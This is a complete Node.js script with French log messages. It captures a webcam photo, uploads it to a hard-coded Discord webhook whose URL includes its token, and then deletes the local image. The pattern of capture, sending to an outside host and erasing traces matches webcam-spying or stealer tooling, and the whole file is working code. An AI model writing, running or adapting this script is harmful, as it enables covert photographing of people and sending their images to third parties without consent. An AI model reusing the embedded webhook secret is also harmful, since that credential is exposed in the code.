const NodeWebcam = require('node-webcam');
const axios = require('axios');
const FormData = require('form-data');
const fs = require('fs');
const path = require('path');

// ───── CONFIG ─────
const WEBHOOK_URL = 'https://discord.com/api/webhooks/1578522851277803614/x26yiGpxYgDvNO1GcgniXZAuXbGyO2xiNDL0W2s4_fZghYUyJmf2Us9xw9oGSaimi7No';
const IMAGE_PATH = path.join(__dirname, 'snap.jpg');
// ─────────────────

const webcam = NodeWebcam.create({
  width: 1280,
  height: 720,
  quality: 90,
  output: 'jpg',
  device: false,
  callbackReturn: 'location',
  verbose: false
});

async function takeSnap() {
  return new Promise((resolve, reject) => {
    webcam.capture(IMAGE_PATH, (err, data) => {
      if (err) return reject(err);
      resolve(data);
    });
  });
}

async function sendToWebhook(filePath, content = '📸 Webcam snapshot') {
  const form = new FormData();
  form.append('content', content);
  form.append('file', fs.createReadStream(filePath), {
    filename: path.basename(filePath),
    contentType: 'image/jpeg'
  });

  return axios.post(WEBHOOK_URL, form, {
    headers: form.getHeaders(),
    maxBodyLength: Infinity,
    timeout: 20000
  });
}

(async () => {
  try {
    console.log('[+] Ouverture caméra...');
    await new Promise(r => setTimeout(r, 500));
    
    console.log('[+] Capture...');
    await takeSnap();
    
    const size = fs.statSync(IMAGE_PATH).size;
    if (size < 1024) throw new Error('Fichier trop petit, caméra inaccessible ou pas de webcam branchée.');

    console.log(`[+] Image capturée : ${size} octets`);
    console.log('[+] Envoi au webhook...');
    
    const res = await sendToWebhook(IMAGE_PATH);
    console.log(`[+] Envoyé. Status : ${res.status}`);

    fs.unlinkSync(IMAGE_PATH);
    console.log('[+] Nettoyage terminé.');
  } catch (e) {
    console.error('[-] Erreur :', e.message);
  }
})();